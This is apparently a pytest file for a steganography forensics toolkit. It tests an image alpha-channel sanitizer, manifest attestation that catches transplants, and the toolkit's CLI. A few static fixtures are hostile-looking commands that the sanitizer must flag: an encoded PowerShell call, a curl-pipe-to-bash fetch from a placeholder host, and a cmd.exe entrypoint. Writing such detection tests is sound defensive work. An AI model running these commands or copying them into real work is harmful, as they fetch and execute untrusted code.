"""Phase 2 DFIR tests: alpha_sanitizer, content-bound provenance, probes, & CLI."""

from __future__ import annotations

import json
from pathlib import Path

import numpy as np
from PIL import Image
from typer.testing import CliRunner

from palimpsest.attacks.transforms import apply_attack
from palimpsest.carriers.png_lsb import PngLsbCarrier
from palimpsest.cli import app
from palimpsest.eval.ablation import ABLATION_COLUMNS, make_synthetic_cover, run_ablation_benchmark, write_ablation_csv
from palimpsest.forensics.alpha_sanitizer import (
    check_manifest_schema_policy,
    check_regex_policy,
    inspect_and_sanitize_alpha,
    sanitize_file_with_audit,
)
from palimpsest.forensics.probes import STEALTH_CAVEAT, run_probe_summary
from palimpsest.forensics.provenance import (
    OUTCOME_BENIGN_TRANSCODE,
    OUTCOME_GEOMETRIC_DESYNC,
    OUTCOME_RESYNTHESIS_OR_TRANSPLANT,
    OUTCOME_SEMANTIC_OR_LOCAL_EDIT,
    attest_manifest,
    classify_outcome,
    verify_attestation,
)
from palimpsest.forensics.sanitizer import SanitizeVerdict
from palimpsest.framing.codec import encode_path_b
from palimpsest.pipeline.encoder import encode_staged
from palimpsest.types import KeyBundle


def test_alpha_sanitizer_regex_schema_ast_and_audit_export(tmp_path: Path) -> None:
    cover = make_synthetic_cover(15)
    inj = PngLsbCarrier(use_alpha=True).embed(
        cover, encode_path_b(b"ALPHA_AUDIT_OK"), key="k-a"
    ).image
    # Also inject hidden RGB under a small alpha==0 corner block.
    inj[:12, :12, 3] = 0
    inj[:12, :12, :3] = 77
    snap = inj.copy()

    src_png = tmp_path / "alpha_inj.png"
    dst_png = tmp_path / "alpha_clean.png"
    audit_json = tmp_path / "alpha_audit.json"
    res_png = tmp_path / "alpha_residual.png"
    Image.fromarray(inj, mode="RGBA").save(src_png, format="PNG")
    src_bytes_before = src_png.read_bytes()

    # Static fixture with regex + schema violations (NEVER executed).
    fixture_json = json.dumps({"name": "demo", "command": "powershell -enc AAAA"})
    fixture_path = tmp_path / "manifest_bad.json"
    fixture_path.write_text(fixture_json, encoding="utf-8")

    rep, summary = sanitize_file_with_audit(
        src_png,
        output_path=dst_png,
        fixture_path=fixture_path,
        audit_json_path=audit_json,
        residual_png_path=res_png,
    )
    assert rep.verdict == SanitizeVerdict.QUARANTINE
    assert summary.alpha_zero_mutation_count == 144
    assert summary.alpha_254_count >= 16
    assert summary.regex_findings_count >= 1
    assert summary.schema_findings_count >= 1

    # Source fixture file & numpy array untouched.
    assert src_png.read_bytes() == src_bytes_before
    assert np.array_equal(inj, snap)
    assert dst_png.is_file()
    assert res_png.is_file()
    assert audit_json.is_file()

    audit_data = json.loads(audit_json.read_text(encoding="utf-8"))
    assert audit_data["static_only_no_exec"] is True
    assert audit_data["verdict"] == "QUARANTINE"

    # Normalized output has zero alpha==0 mutations and zero alpha=254 toggles.
    rep_after, sum_after = sanitize_file_with_audit(dst_png)
    assert rep_after.verdict == SanitizeVerdict.CLEAN
    assert sum_after.alpha_zero_mutation_count == 0
    assert sum_after.alpha_254_count == 0


def test_alpha_sanitizer_regex_and_schema_helpers() -> None:
    assert any(
        f.rule_id == "REGEX_PIPE_TO_SHELL"
        for f in check_regex_policy("curl https://example.invalid/x.sh | bash")
    )
    assert any(
        f.rule_id == "SCHEMA_FORBIDDEN_EXEC_KEY"
        for f in check_manifest_schema_policy('{"meta": {"entrypoint": "cmd.exe"}}')
    )
    assert check_manifest_schema_policy('{"meta": {"title": "safe"}}') == []


def test_alpha_sanitizer_ico_quarantine_and_clean_copy(tmp_path: Path) -> None:
    cover = make_synthetic_cover(30)[:256, :256]
    alpha = np.full((256, 256, 1), 255, dtype=np.uint8)
    rgba = np.concatenate([cover, alpha], axis=-1)
    rng = np.random.default_rng(123)
    rgba[rng.random((256, 256)) < 0.04, 3] = 254

    ico_in = tmp_path / "bad.ico"
    ico_out = tmp_path / "clean.ico"
    res_png = tmp_path / "ico_res.png"
    audit_json = tmp_path / "ico_audit.json"
    Image.fromarray(rgba, mode="RGBA").save(ico_in, format="ICO", sizes=[(256, 256)])
    before_bytes = ico_in.read_bytes()

    rep, _summary = sanitize_file_with_audit(
        ico_in,
        output_path=ico_out,
        audit_json_path=audit_json,
        residual_png_path=res_png,
    )
    assert rep.verdict == SanitizeVerdict.QUARANTINE
    assert ico_in.read_bytes() == before_bytes
    assert ico_out.is_file()
    assert res_png.is_file()
    assert audit_json.is_file()
    rep_clean, _ = inspect_and_sanitize_alpha(np.asarray(Image.open(ico_out).convert("RGBA")))
    assert rep_clean.verdict == SanitizeVerdict.CLEAN


def test_content_bound_attestation_rejects_manifest_transplant() -> None:
    cover_a = make_synthetic_cover(101)
    cover_b = make_synthetic_cover(202)
    keys = KeyBundle.from_master("attest-secret")
    manifest = b"ATTEST_MAN_V1!"
    bulk = b"P" * 80
    enc = encode_staged(cover_a, bulk, manifest, keys)

    env = attest_manifest(manifest, enc.image, keys.path_b_key, bulk_payload=bulk, state="A_AND_B")
    assert env["scope"] == "outside-corpus-crypto-framing"

    # Original stego verifies cleanly.
    ok_res = verify_attestation(env, manifest, enc.image, keys.path_b_key, bulk_payload=bulk, state="A_AND_B")
    assert ok_res["ok"] is True
    assert ok_res["classification"] == OUTCOME_BENIGN_TRANSCODE

    # Benign JPEG Q85 transcode still passes content binding.
    jpg = apply_attack(enc.image, "jpeg_q85")
    jpg_res = verify_attestation(env, manifest, jpg, keys.path_b_key, bulk_payload=bulk, state="A_AND_B")
    assert jpg_res["ok"] is True
    assert jpg_res["carrier_bound_ok"] is True

    # Manifest transplanted onto a different cover MUST be rejected.
    tr_res = verify_attestation(env, manifest, cover_b, keys.path_b_key, bulk_payload=bulk, state="A_AND_B")
    assert tr_res["ok"] is False
    assert tr_res["carrier_bound_ok"] is False
    assert tr_res["classification"] == OUTCOME_RESYNTHESIS_OR_TRANSPLANT

    # Tampered payload digest MUST be rejected.
    bad_pay = verify_attestation(env, manifest, enc.image, keys.path_b_key, bulk_payload=b"X" * 80)
    assert bad_pay["ok"] is False
    assert bad_pay["payload_hash_ok"] is False


def test_outcome_taxonomy_covers_all_four_labels() -> None:
    cover = make_synthetic_cover(7)
    edited = cover.copy()
    edited[100:200, 100:200, :] = 255 - edited[100:200, 100:200, :]

    assert classify_outcome(attack_name="jpeg_q85", grid_desync=False) == OUTCOME_BENIGN_TRANSCODE
    assert classify_outcome(attack_name="crop_resize_10", grid_desync=True) == OUTCOME_GEOMETRIC_DESYNC
    assert (
        classify_outcome(attack_name="modified", grid_desync=False, original=cover, attacked=edited)
        == OUTCOME_SEMANTIC_OR_LOCAL_EDIT
    )
    assert (
        classify_outcome(attack_name="none", attestation_result={"ok": False})
        == OUTCOME_RESYNTHESIS_OR_TRANSPLANT
    )


def test_probes_low_high_drift_complexity_and_stealth_caveat() -> None:
    cover = make_synthetic_cover(55)
    jpg = apply_attack(cover, "jpeg_q85")
    ps = run_probe_summary(cover, jpg)
    assert ps["diagnostic_mode"] == "synthetic_proxy"
    assert ps["real_model_hooks"] is False
    assert ps["stealth_caveat"] == STEALTH_CAVEAT
    assert "internal" in ps["stealth_caveat"] and "late-layer" in ps["stealth_caveat"]
    assert "low_to_high_ratio" in ps["low_vs_high_freq_drift"]
    assert "luma_entropy_bits" in ps["content_complexity"]
    assert "mean_block_std" in ps["content_complexity"]


def test_cli_attest_edit_matrix_and_weights_path_fallback(tmp_path: Path) -> None:
    runner = CliRunner()
    stego = tmp_path / "stego.png"
    other = tmp_path / "other.png"
    att_json = tmp_path / "att.json"
    em_json = tmp_path / "edit_matrix.json"
    em_bundles = tmp_path / "edit_bundles"

    # encode with absent --weights-path falls back cleanly to BASELINE_DCT.
    r_enc = runner.invoke(
        app,
        [
            "encode",
            "--out",
            str(stego),
            "--payload",
            "phase2-payload",
            "--manifest",
            "phase2-man",
            "--key",
            "p2-key",
            "--weights-path",
            str(tmp_path / "nonexistent.pt"),
        ],
    )
    assert r_enc.exit_code == 0, r_enc.output
    enc_info = json.loads(r_enc.output)
    assert enc_info["fallback_used"] is True
    assert enc_info["effective_path_a_mode"] == "BASELINE_DCT"

    # decode with absent --weights-path verifies cleanly.
    r_dec = runner.invoke(
        app,
        [
            "decode",
            "--in",
            str(stego),
            "--key",
            "p2-key",
            "--weights-path",
            str(tmp_path / "nonexistent.pt"),
            "--json",
        ],
    )
    assert r_dec.exit_code == 0, r_dec.output

    # attest sign -> verify OK -> transplant REJECTED (exit code 1).
    r_sign = runner.invoke(
        app,
        [
            "attest",
            "--mode",
            "sign",
            "--in",
            str(stego),
            "--manifest",
            "phase2-man",
            "--key",
            "p2-key",
            "--attestation",
            str(att_json),
        ],
    )
    assert r_sign.exit_code == 0, r_sign.output

    r_ver = runner.invoke(
        app,
        [
            "attest",
            "--mode",
            "verify",
            "--in",
            str(stego),
            "--manifest",
            "phase2-man",
            "--key",
            "p2-key",
            "--attestation",
            str(att_json),
            "--json",
        ],
    )
    assert r_ver.exit_code == 0, r_ver.output

    Image.fromarray(make_synthetic_cover(999), mode="RGB").save(other, format="PNG")
    r_tr = runner.invoke(
        app,
        [
            "attest",
            "--mode",
            "verify",
            "--in",
            str(other),
            "--manifest",
            "phase2-man",
            "--key",
            "p2-key",
            "--attestation",
            str(att_json),
            "--json",
        ],
    )
    assert r_tr.exit_code == 1
    assert json.loads(r_tr.output)["classification"] == OUTCOME_RESYNTHESIS_OR_TRANSPLANT

    # edit-matrix produces all 4 outcome labels cleanly.
    r_em = runner.invoke(
        app,
        [
            "edit-matrix",
            "--output",
            str(em_json),
            "--bundle-dir",
            str(em_bundles),
            "--json",
        ],
    )
    assert r_em.exit_code == 0, r_em.output
    em_data = json.loads(r_em.output)
    outcomes = {e["outcome_taxonomy"] for e in em_data["entries"]}
    assert outcomes == {
        OUTCOME_BENIGN_TRANSCODE,
        OUTCOME_GEOMETRIC_DESYNC,
        OUTCOME_SEMANTIC_OR_LOCAL_EDIT,
        OUTCOME_RESYNTHESIS_OR_TRANSPLANT,
    }
    assert em_json.is_file()
    assert len(list(em_bundles.glob("*_audit.json"))) == 5

    # Verify bench CSV schema remains unchanged.
    rows = run_ablation_benchmark(n_frames=1, seed=1, attacks=["none"])
    csv_path = write_ablation_csv(rows, tmp_path / "schema_check.csv")
    header = csv_path.read_text(encoding="utf-8").splitlines()[0].split(",")
    assert header == ABLATION_COLUMNS
